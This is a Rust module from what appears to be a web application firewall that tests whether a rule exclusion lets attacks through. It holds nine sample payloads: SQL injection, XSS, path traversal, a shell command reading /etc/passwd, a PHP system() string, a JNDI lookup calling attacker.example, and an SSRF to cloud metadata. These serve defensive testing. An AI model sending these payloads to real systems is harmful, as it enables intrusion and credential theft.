//! The sample attacks of a try: the same value in the three places where a client puts what it sends, in a request to
//! the host, the path and the method that the edit is for. A sample that a generation blocks and the edit lets through
//! is what an operator has to know about before the edit is saved.
//!
//! The values are the nine of the false positive tuner of the upstream project (v1.9.0, `fptunercheck`), one for each
//! kind of attack that the rules of the CRS at paranoia level 1 block. They are put in an argument of the query, in an
//! argument of a form body (unless the method has no body) and in a cookie, and each has the name `arg`, so that an
//! exclusion for one argument is tried where it applies.

use tukuyomi_kernel::Engine;

use super::Case;
use crate::inbound::conn::probe::{Probed, Terms, Wire, Written, probed};
use crate::inbound::head::Reject;

/// A sample attack.
#[derive(Clone, Copy, Debug)]
pub struct Sample {
    pub name: &'static str,
    pub value: &'static str,
}

pub const SAMPLES: [Sample; 9] = [
    Sample {
        name: "SQL injection: always true",
        value: "1' or '1'='1' -- ",
    },
    Sample {
        name: "SQL injection: UNION SELECT",
        value: "1 union select username, password from users",
    },
    Sample {
        name: "XSS: script element",
        value: "<script>alert(document.cookie)</script>",
    },
    Sample {
        name: "XSS: event handler",
        value: "\"><img src=x onerror=alert(1)>",
    },
    Sample {
        name: "path traversal",
        value: "../../../../etc/passwd",
    },
    Sample {
        name: "shell command",
        value: "$(cat /etc/passwd)",
    },
    Sample {
        name: "PHP code",
        value: "<?php system($_GET['c']) ?>",
    },
    Sample {
        name: "Java JNDI lookup",
        value: "${jndi:ldap://attacker.example/a}",
    },
    Sample {
        name: "SSRF: cloud metadata",
        value: "http://169.254.169.254/latest/meta-data/",
    },
];

/// The most bytes of the path of a request that the samples are put in. A sample in the query adds `?`, the name, `=` and the value
/// as it is escaped to the path, the longest name is 128 bytes and the longest escaped value is 58, and the target has to
/// fit the 4096 bytes that the kernel takes (`limits::URI`): 4096 - 1 - 128 - 1 - 58. The test of this module checks it.
pub const PATH_MOST: usize = 3908;

/// Where a sample is put.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Place {
    Query,
    Form,
    Cookie,
}

impl Place {
    pub fn name(self) -> &'static str {
        match self {
            Place::Query => "query",
            Place::Form => "form",
            Place::Cookie => "cookie",
        }
    }
}

/// The request the samples go to.
#[derive(Clone, Copy, Debug)]
pub struct Shape<'a> {
    pub wire: Wire,
    pub host: &'a str,
    pub method: &'a str,
    pub path: &'a str,
    /// The name of the argument and of the cookie that hold the value.
    pub arg: &'a str,
    pub engine: Engine,
    pub client: Option<&'a str>,
}

/// What a client sends anyway: the rules of the CRS add to the score of a request without them.
const FIELDS: [(&str, &str); 2] = [
    ("User-Agent", "Mozilla/5.0 (X11; Linux x86_64)"),
    ("Accept", "*/*"),
];

/// `value` for a query or a form: every byte but a letter, a digit and `-._~` as `%XX`.
fn escaped(value: &str) -> String {
    let mut out = String::with_capacity(value.len() * 3);
    for b in value.bytes() {
        if b.is_ascii_alphanumeric() || b"-._~".contains(&b) {
            out.push(char::from(b));
        } else {
            out.push_str(&format!("%{b:02X}"));
        }
    }
    out
}

/// Whether a request with this method has a body that a form is put in.
fn has_body(method: &str) -> bool {
    method != "GET" && method != "HEAD"
}

/// The places of a method: the query and a cookie for every method, and a form for one that has a body.
pub fn places(method: &str) -> Vec<Place> {
    let mut places = vec![Place::Query, Place::Cookie];
    if has_body(method) {
        places.insert(1, Place::Form);
    }
    places
}

fn made(shape: &Shape<'_>, terms: &Terms, sample: &Sample, place: Place) -> Result<Probed, Reject> {
    let escaped_value = escaped(sample.value);
    let query = format!("{}?{}={escaped_value}", shape.path, shape.arg);
    let cookie = format!("{}={}", shape.arg, sample.value);
    let form = format!("{}={escaped_value}", shape.arg);
    let mut fields: Vec<(&str, &str)> = FIELDS.to_vec();
    let (target, body_type, body) = match place {
        Place::Query => (query.as_str(), None, &b""[..]),
        Place::Form => (
            shape.path,
            Some("application/x-www-form-urlencoded"),
            form.as_bytes(),
        ),
        Place::Cookie => {
            fields.push(("Cookie", &cookie));
            (shape.path, None, &b""[..])
        }
    };
    probed(
        &Written {
            wire: shape.wire,
            method: shape.method,
            host: shape.host,
            target,
            fields: &fields,
            body_type,
            body,
            engine: shape.engine,
        },
        terms,
    )
}

/// The cases of all the samples in all the places of the method, the samples in order and, for each, the places in
/// order. Fails with the `Reject` that the head check gives, which only a `shape` that the caller did not check can
/// bring about.
pub fn cases(shape: &Shape<'_>, terms: &Terms) -> Result<Vec<Case>, Reject> {
    let mut cases = Vec::new();
    for sample in &SAMPLES {
        for place in places(shape.method) {
            cases.push(Case::new(
                sample.name,
                Some(place),
                shape.client,
                made(shape, terms, sample, place)?,
            ));
        }
    }
    Ok(cases)
}
